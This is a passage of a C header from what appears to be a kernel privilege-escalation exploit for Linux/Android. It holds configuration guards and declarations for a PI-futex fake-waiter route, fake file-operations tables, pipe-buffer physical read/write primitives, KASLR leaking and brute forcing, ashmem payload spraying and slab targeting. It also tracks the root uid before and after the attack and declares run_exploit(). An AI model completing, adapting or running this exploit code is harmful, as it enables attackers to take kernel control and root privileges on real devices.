#if RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !RMG_DIAG_PI_DYNAMIC_BIG_ROLES || !RMG_DIAG_PI_STRICT_PLACEMENT || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_PREFER_HELPER6_CONSUMER5) || \
     !RMG_DIAG_PI_PREFER_HELPER6_CONSUMER5 || \
     !defined(RMG_DIAG_URING_DELTA_FOPS_READBACK) || \
     !RMG_DIAG_URING_DELTA_FOPS_READBACK || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_PIPE_PHYSRW_ONLY) && RMG_DIAG_PIPE_PHYSRW_ONLY))
#error "pre-trigger PI 4/5 requirement needs the guarded adaptive Field-18 diagnostic"
#endif
#if RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS < 0 || \
    RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS > 30000
#error "post-reclaim PI role wait must be between 0 and 30000 ms"
#endif
#if RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS > 0 && \
    (!RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER || \
     !RMG_DIAG_PI_DYNAMIC_BIG_ROLES || !RMG_DIAG_PI_STRICT_PLACEMENT || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "post-reclaim PI role wait requires guarded adaptive Field-18 diagnostics"
#endif
#if RMG_DIAG_COW_DYNAMIC_BIG_ROLES && !RMG_DIAG_COW_STRICT_PLACEMENT
#error "dynamic COW roles require strict COW placement checks"
#endif
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT && \
    (!RMG_DIAG_COW_DYNAMIC_BIG_ROLES || !RMG_DIAG_COW_STRICT_PLACEMENT)
#error "role-aware COW preflight requires dynamic roles and strict placement"
#endif
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT && RMG_DIAG_COW_REQUIRE_CPUS_67
#error "select either the fixed CPU 6/7 or role-aware COW preflight"
#endif
#if RMG_PI_DYNAMIC_ROLE_PLACEMENT
#if !defined(APP_PAYLOAD) || !APP_PAYLOAD
#error "route-level dynamic placement is only available in the app payload"
#endif
#if RMG_DIAG_COW_STRICT_PLACEMENT || RMG_DIAG_PI_STRICT_PLACEMENT || \
    RMG_DIAG_PI_DYNAMIC_BIG_ROLES || RMG_DIAG_COW_DYNAMIC_BIG_ROLES || \
    RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT || RMG_DIAG_COW_REQUIRE_CPUS_67 || \
    (defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY) || \
    (defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY) || \
    (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
     RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    (defined(RMG_DIAG_FOPS_READBACK_ONLY) && RMG_DIAG_FOPS_READBACK_ONLY) || \
    (defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
     RMG_DIAG_FDSET_PREFLIGHT_ONLY) || \
    (defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && \
     RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    (defined(RMG_DIAG_COW_CONSUMER_AFFINITY) && \
     RMG_DIAG_COW_CONSUMER_AFFINITY) || \
    (defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
     RMG_DIAG_COW_PARENT_AFFINITY_ONLY) || \
    (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE) || \
    (defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF) || \
    (defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
    (defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
     RMG_DIAG_CONTROLLED_RECLAIM_ONLY) || \
    (defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY) || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY)
#error "route-level dynamic placement cannot be combined with stop-only diagnostics"
#endif
#if RMG_PI_ROUTE_WAITER_CPU < 0 || RMG_PI_ROUTE_WAITER_CPU > 63 || \
    RMG_PI_ROUTE_HELPER_CPU < 0 || RMG_PI_ROUTE_HELPER_CPU > 63 || \
    RMG_PI_ROUTE_CONSUMER_CPU < 0 || RMG_PI_ROUTE_CONSUMER_CPU > 63 || \
    RMG_PI_ROUTE_WAITER_CPU == RMG_PI_ROUTE_HELPER_CPU || \
    RMG_PI_ROUTE_WAITER_CPU == RMG_PI_ROUTE_CONSUMER_CPU || \
    RMG_PI_ROUTE_HELPER_CPU == RMG_PI_ROUTE_CONSUMER_CPU
#error "route-level dynamic placement requires three distinct valid CPU roles"
#endif
#endif
#define RMG_DIAG_DYNAMIC_BIG_ROLES \
  (RMG_DIAG_PI_DYNAMIC_BIG_ROLES || RMG_DIAG_COW_DYNAMIC_BIG_ROLES || \
   RMG_PI_DYNAMIC_ROLE_PLACEMENT)
#define RMG_DIAG_STRICT_ROLE_PLACEMENT \
  (RMG_DIAG_COW_STRICT_PLACEMENT || RMG_DIAG_PI_STRICT_PLACEMENT || \
   RMG_PI_DYNAMIC_ROLE_PLACEMENT)
#if RMG_DIAG_CFI_POINTER_READBACK_ONLY && \
    (RMG_DIAG_PI_STRICT_PLACEMENT || RMG_DIAG_PI_DYNAMIC_BIG_ROLES || \
     (!RMG_PI_DYNAMIC_ROLE_PLACEMENT && \
      (RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_HELPER_CPU || \
       RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_CONSUMER_CPU || \
       RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
       RMG_DIAG_COW_HELPER_CPU == RMG_DIAG_COW_CONSUMER_CPU || \
       RMG_DIAG_COW_HELPER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
       RMG_DIAG_COW_CONSUMER_CPU == RMG_DIAG_COW_OBSERVER_CPU)))
#error "CFI pointer readback requires dynamic route roles or distinct fixed roles with preflight"
#endif
#if RMG_DIAG_PI_ALLOW_ROLE_MASK_RESTORE_DRIFT && \
    (!RMG_DIAG_PI_STRICT_PLACEMENT || !RMG_DIAG_PI_DYNAMIC_BIG_ROLES)
#error "PI mask-restore drift requires strict dynamic PI roles"
#endif
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
    RMG_DIAG_UCLAMP_TRIGGER_ONLY && \
    (!RMG_DIAG_PI_PROBE_ONLY || !RMG_DIAG_FOPS_READBACK_ONLY || \
     !RMG_DIAG_DURABLE_LOG || !RMG_DIAG_PI_STRICT_PLACEMENT || \
     !RMG_DIAG_PI_DYNAMIC_BIG_ROLES || !RMG_DIAG_URING_FIELD_TRACE || \
     !RMG_DIAG_URING_FIELD_VALUE_TRACE || \
     !RMG_DIAG_URING_DELTA_FOPS_READBACK)
#error "uclamp CFI-only mode requires the guarded dynamic ring-readback route"
#endif
#ifndef RMG_DIAG_COW_WAITER_CPU
#define RMG_DIAG_COW_WAITER_CPU 6
#endif
#ifndef RMG_DIAG_COW_CONSUMER_CPU
#define RMG_DIAG_COW_CONSUMER_CPU 7
#endif
#ifndef RMG_DIAG_COW_HELPER_CPU
#define RMG_DIAG_COW_HELPER_CPU 5
#endif
#ifndef RMG_DIAG_COW_OBSERVER_CPU
#define RMG_DIAG_COW_OBSERVER_CPU 0
#endif
#ifndef RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE
#define RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE 0
#endif
#ifndef RMG_DIAG_COW_HELPER_AFFINITY_TRACE
#define RMG_DIAG_COW_HELPER_AFFINITY_TRACE 0
#endif
#if RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE
extern atomic_int route_consumer_role_cpu;
#endif

#if RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
     !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
     !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER || \
     !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
     !RMG_DIAG_COW_CONSUMER_AFFINITY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     RMG_DIAG_COW_STRICT_PLACEMENT || RMG_DIAG_PI_STRICT_PLACEMENT)
#error "dynamic COW consumer placement requires the bounded passive COW-only diagnostic"
#endif

#if RMG_DIAG_COW_HELPER_AFFINITY_TRACE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
     !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
     !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     RMG_DIAG_COW_STRICT_PLACEMENT || RMG_DIAG_PI_STRICT_PLACEMENT)
#error "COW helper affinity trace requires the bounded passive COW-only diagnostic"
#endif

#if RMG_PI_DYNAMIC_ROLE_PLACEMENT
#define RMG_PI_ROLE_WAITER_CPU RMG_PI_ROUTE_WAITER_CPU
#define RMG_PI_ROLE_HELPER_BASE_CPU RMG_PI_ROUTE_HELPER_CPU
#define RMG_PI_ROLE_CONSUMER_BASE_CPU RMG_PI_ROUTE_CONSUMER_CPU
#else
#if RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT
extern atomic_int rmg_diag_pi_selected_strict_waiter_cpu;
#define RMG_PI_ROLE_WAITER_CPU \
  atomic_load_explicit(&rmg_diag_pi_selected_strict_waiter_cpu, \
                       memory_order_acquire)
#else
#define RMG_PI_ROLE_WAITER_CPU RMG_DIAG_COW_WAITER_CPU
#endif
#define RMG_PI_ROLE_HELPER_BASE_CPU RMG_DIAG_COW_HELPER_CPU
#define RMG_PI_ROLE_CONSUMER_BASE_CPU RMG_DIAG_COW_CONSUMER_CPU
#endif

#if RMG_DIAG_DYNAMIC_BIG_ROLES
extern int rmg_diag_pi_dynamic_helper_cpu;
extern int rmg_diag_pi_dynamic_consumer_cpu;
static inline int rmg_diag_pi_helper_cpu(void) {
  int cpu = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu, __ATOMIC_ACQUIRE);
  return cpu >= 0 ? cpu : RMG_PI_ROLE_HELPER_BASE_CPU;
}
#else
static inline int rmg_diag_pi_helper_cpu(void) {
  return RMG_DIAG_COW_HELPER_CPU;
}
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
static inline int rmg_diag_pi_consumer_cpu(void) {
  return atomic_load_explicit(&route_consumer_role_cpu,
                              memory_order_acquire);
}
#elif RMG_DIAG_DYNAMIC_BIG_ROLES
static inline int rmg_diag_pi_consumer_cpu(void) {
  int cpu = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                            __ATOMIC_ACQUIRE);
  return cpu >= 0 ? cpu : RMG_PI_ROLE_CONSUMER_BASE_CPU;
}
#else
static inline int rmg_diag_pi_consumer_cpu(void) {
  return RMG_DIAG_COW_CONSUMER_CPU;
}
#endif

#if RMG_DIAG_COW_STRICT_PLACEMENT
#if !defined(APP_PAYLOAD) || !APP_PAYLOAD || \
    !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
    !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    (!RMG_DIAG_COW_REQUIRE_CPUS_67 && \
     !RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT) || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER
#error "strict COW placement requires the guarded app COW-only observer"
#endif
#if (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE) || \
    (defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF) || \
    (defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
    (defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
     RMG_DIAG_CONTROLLED_RECLAIM_ONLY) || \
    (defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY) || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
    (defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
     RMG_DIAG_FDSET_PREFLIGHT_ONLY) || \
    (defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY) || \
    (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
     RMG_DIAG_UCLAMP_TRIGGER_ONLY)
#error "strict COW placement cannot be combined with another route"
#endif
#if RMG_DIAG_COW_WAITER_CPU < 0 || RMG_DIAG_COW_WAITER_CPU > 63 || \
    RMG_DIAG_COW_CONSUMER_CPU < 0 || RMG_DIAG_COW_CONSUMER_CPU > 63 || \
    RMG_DIAG_COW_HELPER_CPU < 0 || RMG_DIAG_COW_HELPER_CPU > 63 || \
    RMG_DIAG_COW_OBSERVER_CPU < 0 || RMG_DIAG_COW_OBSERVER_CPU > 63
#error "strict COW CPU assignments must fit the diagnostic CPU mask"
#endif
#if RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_CONSUMER_CPU || \
    RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_HELPER_CPU || \
    RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
    RMG_DIAG_COW_CONSUMER_CPU == RMG_DIAG_COW_HELPER_CPU || \
    RMG_DIAG_COW_CONSUMER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
    RMG_DIAG_COW_HELPER_CPU == RMG_DIAG_COW_OBSERVER_CPU
#error "strict COW thread roles require distinct CPUs"
#endif
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT
#if !defined(APP_PAYLOAD) || !APP_PAYLOAD || \
    !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
    !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
    !RMG_DIAG_FOPS_READBACK_ONLY || \
    !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
    !RMG_DIAG_COW_CONSUMER_AFFINITY || \
    !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG
#error "strict PI placement requires guarded PI/uclamp tracing and durable logs"
#endif
#if (defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY) || \
    (defined(RMG_DIAG_COW_REQUIRE_CPUS_67) && \
     RMG_DIAG_COW_REQUIRE_CPUS_67) || \
    RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT || \
    (defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
     RMG_DIAG_COW_PARENT_AFFINITY_ONLY) || \
    (defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET) || \
    (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE) || \
    (defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF) || \
    (defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
    (defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
     RMG_DIAG_CONTROLLED_RECLAIM_ONLY) || \
    (defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY) || \
    (defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
     RMG_DIAG_FDSET_PREFLIGHT_ONLY)
#error "strict PI placement cannot be combined with another diagnostic route"
#endif
#if RMG_DIAG_COW_WAITER_CPU < 0 || RMG_DIAG_COW_WAITER_CPU > 63 || \
    RMG_DIAG_COW_CONSUMER_CPU < 0 || RMG_DIAG_COW_CONSUMER_CPU > 63 || \
    RMG_DIAG_COW_HELPER_CPU < 0 || RMG_DIAG_COW_HELPER_CPU > 63 || \
    RMG_DIAG_COW_OBSERVER_CPU < 0 || RMG_DIAG_COW_OBSERVER_CPU > 63 || \
    RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_CONSUMER_CPU || \
    RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_HELPER_CPU || \
    RMG_DIAG_COW_WAITER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
    RMG_DIAG_COW_CONSUMER_CPU == RMG_DIAG_COW_HELPER_CPU || \
    RMG_DIAG_COW_CONSUMER_CPU == RMG_DIAG_COW_OBSERVER_CPU || \
    RMG_DIAG_COW_HELPER_CPU == RMG_DIAG_COW_OBSERVER_CPU
#error "strict PI placement requires four distinct valid CPU roles"
#endif
#endif

#define CONSUMER_MAX_CALLS 1
#define PSELECT_ROUTE_NFDS 320
#define PSELECT_CONSUMER_NICE 19
#define PSELECT_CONSUMER_BURST_CALLS 1
#ifndef PSELECT_ENTER_DELAY_USEC
#define PSELECT_ENTER_DELAY_USEC 50000
#endif
#ifndef SLIDE_WAITER_WAKE_STATE
#define SLIDE_WAITER_WAKE_STATE 3
#endif
#ifndef SLIDE_LOCK_OWNER_VALUE
#define SLIDE_LOCK_OWNER_VALUE 0ULL
#endif
#ifndef LEGACY_RT_MUTEX_WAITER
#define LEGACY_RT_MUTEX_WAITER 0
#endif
#ifndef COMPACT_RT_MUTEX_WAITER
#define COMPACT_RT_MUTEX_WAITER 0
#endif
#if LEGACY_RT_MUTEX_WAITER && COMPACT_RT_MUTEX_WAITER
#error "select only one rt_mutex_waiter layout"
#endif
#ifndef FAKE_WAITER_LAYOUT_SIZE
#define FAKE_WAITER_LAYOUT_SIZE (FAKE_WAITER_WW_CTX_OFF + sizeof(uint64_t))
#endif
#define PSELECT_TIMEOUT_SEC 1
#ifndef ROUTE_WAIT_SECONDS
#define ROUTE_WAIT_SECONDS 8
#endif
#define SLIDE_NFULNL_LOGGER_NAME \
  P0_DATA_ALIAS_CONST(SLIDE_NFULNL_LOGGER_NAME_IMAGE)
#define SLIDE_NFULNL_LOGGER_OBJECT \
  P0_DATA_ALIAS_CONST(SLIDE_NFULNL_LOGGER_OBJECT_IMAGE)
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR \
  P0_DATA_ALIAS_CONST(SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE)
#ifndef SLIDE_WAITER_TREE_LEFT
#define SLIDE_WAITER_TREE_LEFT SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR
#endif
#define SLIDE_INIT_TASK P0_DATA_ALIAS_CONST(SLIDE_INIT_TASK_IMAGE)
#ifndef SLIDE_WAITER_TASK
#define SLIDE_WAITER_TASK SLIDE_INIT_TASK
#endif
#define SLIDE_ROOT_TASK_GROUP \
  P0_DATA_ALIAS_CONST(SLIDE_ROOT_TASK_GROUP_IMAGE)
#define SLIDE_SYSCTL_BOOTID P0_DATA_ALIAS_CONST(SLIDE_SYSCTL_BOOTID_IMAGE)

#define PAGE_PAYLOAD_FOPS 0
#define PAGE_PAYLOAD_SLIDE 1
#define PAGE_PAYLOAD_MISC_READ 2
#define PAGE_PAYLOAD_MISC_WRITE 3

struct kernelsnitch_shared_state;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
  uint32_t sched_util_min;
  uint32_t sched_util_max;
};

struct sched_uclamp_call_trace {
  int recorded;
  int tid;
  unsigned long long poll;
  int waiter_state;
  int trigger_gate;
  int runnable_after_gate;
  int pselect_active;
  int pselect_active_after_sample;
  long long call_start_us;
  long long call_end_us;
  int call_us;
  long get_ret;
  int get_errno;
  uint32_t sched_policy;
  int32_t sched_nice;
  int32_t sched_nice_after;
  uint64_t sched_flags_before;
  uint64_t sched_flags_after;
  uint32_t sched_util_min;
  uint32_t sched_util_max;
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
  int stat_priority_before;
  int stat_priority_after;
#endif
  int set_attempted;
  long set_ret;
  int set_errno;
  long post_get_ret;
  int post_get_errno;
  uint32_t post_sched_policy;
  int32_t post_sched_nice;
  uint64_t post_sched_flags;
  uint32_t post_sched_util_min;
  uint32_t post_sched_util_max;
};

struct mm_ctx {
  size_t mm_cnt;
  pid_t *childs;
  int *memfds;
};

struct user_pipe_buffer {
  uint64_t page;
  uint32_t offset;
  uint32_t len;
  uint64_t ops;
  uint32_t flags;
  uint32_t pad;
  uint64_t private;
};

extern pid_t pipe_prepare_child;
extern uintptr_t page_base;
extern uintptr_t fake_lock;
extern uintptr_t fake_w0;
extern uintptr_t fake_task;
extern uintptr_t fake_parent;
extern uintptr_t fake_right;
extern uintptr_t fake_left;
extern uintptr_t fake_fops;
extern uintptr_t binwrite_target;

#if defined(RMG_DIAG_URING_FIELD_TRACE) && RMG_DIAG_URING_FIELD_TRACE
void controlled_uring_field_trace(const char *stage, int save_baseline);
int controlled_uring_field_trace_has_ring_delta(void);
#endif

extern uint32_t f_wait;
extern uint32_t f_pi_target;
extern uint32_t f_pi_chain;
extern uint32_t f_pi_sanitize;
extern atomic_int route_waiter_core;
extern atomic_int route_waiter_pin_ready;
extern atomic_int route_waiter_pin_errno;
#if RMG_DIAG_PI_WAITER_PIN_EXACT
int rmg_diag_select_exact_waiter_cpu(const char *role);
#endif
extern atomic_int route_consumer_pin_ready;
extern atomic_int route_consumer_pin_errno;
int rmg_diag_route_consumer_tid(void);
extern atomic_int route_placement_error;
extern atomic_int waiter_ready;
extern atomic_int waiter_waiting;
extern atomic_int owner_started;
extern atomic_int owner_chain_done;
extern atomic_int pi_owner_tid;
extern atomic_int route_done;
extern atomic_int waiter_tid;
extern atomic_int punch_consume_go;
extern atomic_int punch_consume_stop;
extern atomic_int consumer_calls;
extern atomic_int consumer_success;
extern atomic_int consumer_walk_us;
extern atomic_int main_route_delay_usec;
extern atomic_int cfi_stage_done;
extern int skip_cfi_stage;
extern atomic_int pipe_prepare_request;
extern atomic_int pipe_prepare_done;
extern ssize_t cfi_write_ret;
extern ssize_t cfi_read_ret;
extern ssize_t cfi_read_slot_ret;
extern ssize_t cfi_owner_ret;
extern ssize_t cfi_restore_ret;
extern uint64_t fops_before;
extern uint64_t fops_after;
extern int root_child_done;
extern char ashmem_path[256];
extern uint32_t root_uid_before;
extern uint32_t root_uid_after;
extern int cfi_attempts;
extern int pipe_stage_attempts;
extern int cfi_dirty_seen;
extern int fops_backing_retention_required;
void retain_route_backing_if_needed(void);
extern int cfi_last_step;
extern int cfi_last_errno;
extern uint64_t kmalloc_pipe_cache;
extern uint64_t kmalloc_normal_1k_cache;
extern uint64_t kmalloc_normal_2k_cache;
extern uint64_t kmalloc_cgroup_1k_cache;
extern uint64_t kmalloc_cgroup_2k_cache;
extern uint64_t candidate_slab_cache;
extern int pipe_cache_gate_ok;
extern int pipe_cache_page_index;
extern int pipe_cache_slot_hit;
extern uint64_t pipe_page_slab_cache[PIPE_CANDIDATE_PAGES];
extern uint32_t pipe_page_type[PIPE_CANDIDATE_PAGES];
extern uintptr_t pipebuf_page_base;
extern uintptr_t pipebuf_addr;
extern int pipebuf_pipe_idx;
extern char physrw_readback[64];
extern char physrw_after_write[64];
extern int physrw_read_ok;
extern int physrw_write_ok;
extern int physrw_restore_attempted;
extern int physrw_restore_ok;
extern int pipe_scan_vmemmap;
extern int pipe_scan_ops;
extern int pipe_scan_len;
extern int pipe_probe_found;
extern uint64_t pipe_probe_page;
extern uint64_t pipe_probe_ops;
extern uint64_t pipe_probe_private;
extern uint32_t pipe_probe_len;
extern uint32_t pipe_probe_flags;
extern uint64_t pipe_scan_first_page;
extern uint64_t pipe_scan_first_ops;
extern uint64_t pipe_scan_q0;
extern uint64_t pipe_scan_q1;
extern uint64_t pipe_scan_q2;
extern uint64_t pipe_scan_q3;
extern uint32_t pipe_scan_first_len;
extern uint32_t pipe_scan_first_flags;
extern uint64_t physrw_read64_before;
extern uint64_t physrw_read64_after;
extern uint64_t physrw_write64_value;
extern int physrw_read64_ok;
extern int physrw_write64_ok;
extern int kaslr_done;
extern uint64_t kaslr_base;
extern uint64_t kaslr_slide;
extern uint64_t slide_bootid_before;
extern uint64_t slide_bootid_after;
extern uint64_t slide_bootid_want;
extern ssize_t slide_bootid_restore_ret;
extern uintptr_t slide_p0_offset;
extern uintptr_t slide_oracle_parent;
extern uintptr_t slide_oracle_target;
extern uintptr_t p0_gate_page_struct;
extern uintptr_t p0_probe_page_struct;
extern int memfd_leak;

int run_exploit(int argc, char **argv);
void run_waiter32_route(void);
void read_first_line(const char *path, char *buf, size_t len);
void log_startup_context(void);
void disable_rseq_for_thread(void);
long futex_op(
    uint32_t *uaddr, int op, uint32_t val,
    const struct timespec *timeout, uint32_t *uaddr2, uint32_t val3);
long sched_setattr_tid(int tid, int nice_value);
long sched_setattr_tid_nochange(int tid);
long sched_setattr_tid_uclamp_nochange(
    int tid, struct sched_uclamp_call_trace *trace);
#if RMG_DIAG_PI_OWNER_NICE1
void rmg_diag_pi_owner_scheduler_snapshot(const char *phase, int tid);
#endif
int try_cache_ashmem_path(const char *path);
int same_rdev_path(const char *path, dev_t rdev);
void init_ashmem_path(void);
int open_ashmem_device(void);
uintptr_t p0_data_alias(uintptr_t image_addr);
uintptr_t p0_alias_image_offset(uintptr_t data_alias);
uintptr_t data_addr(uintptr_t image_addr);
uintptr_t kaslr_image_addr(uintptr_t image_addr);
uintptr_t text_addr(uintptr_t image_addr);
uintptr_t slide_canon_addr(uintptr_t data_alias);
uintptr_t canon_addr(uintptr_t image_addr);
void put64(unsigned char *p, size_t off, uint64_t value);
void put32(unsigned char *p, size_t off, uint32_t value);
void put_fake_fops_table(unsigned char *p, size_t off);
int try_put_blob_no_zeros(int fd, const unsigned char *blob, size_t len);
int try_put_blob_zero_at(int fd, const unsigned char *blob, size_t pos);
int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len);
pid_t clone_child(void);
pid_t clone_leak_child(void);
int open_memfd(pid_t child);
void kill_child(pid_t child);
void close_reclaim_sockets(void);
int reclaim_receiver_fd(void);
void setup_kernelsnitch(void);
int kernelsnitch_collisions_ready(void);
void run_kernelsnitch_bruteforce(void);
uintptr_t cleanup_kernelsnitch(void);
void close_ctx_memfds(struct mm_ctx *ctx);
void free_ctx_storage(struct mm_ctx *ctx);
void cleanup_page_prepare_state(void);
int clone_memfd(void);
void prepare_ctxs(void);
int prepare_skb_payload(uintptr_t base, int payload_mode);
uintptr_t prepare_kernel_page(int payload_mode);
uintptr_t prepare_good_kernel_page(int payload_mode);
int collect_controlled_mm_slab_page(
    const char *caller, uintptr_t *base_out, int target_fds[],
    int *buddy_guard_fd_out, uintptr_t *buddy_base_out);
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
int run_mm_collection_diagnostic(void);
#endif
int release_controlled_mm_slab_page(
    int target_fds[], int *anchor_fd_out, unsigned long *slabs_before_out);
unsigned long controlled_mm_slab_count(void);

void fdset_put_word(fd_set *set, int word, uint64_t value);
void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd);
void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex);
int prepare_route_craft(void);
void do_pselect_fake_lock_route(void);
void do_readiness_pause_route(void);
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
void route_payload_snapshot(const char *stage);
#endif

int slide_leak_kernel_base(void);
#if defined(APP_PAYLOAD) && APP_PAYLOAD
void app_publish_p0_offset(uintptr_t offset);
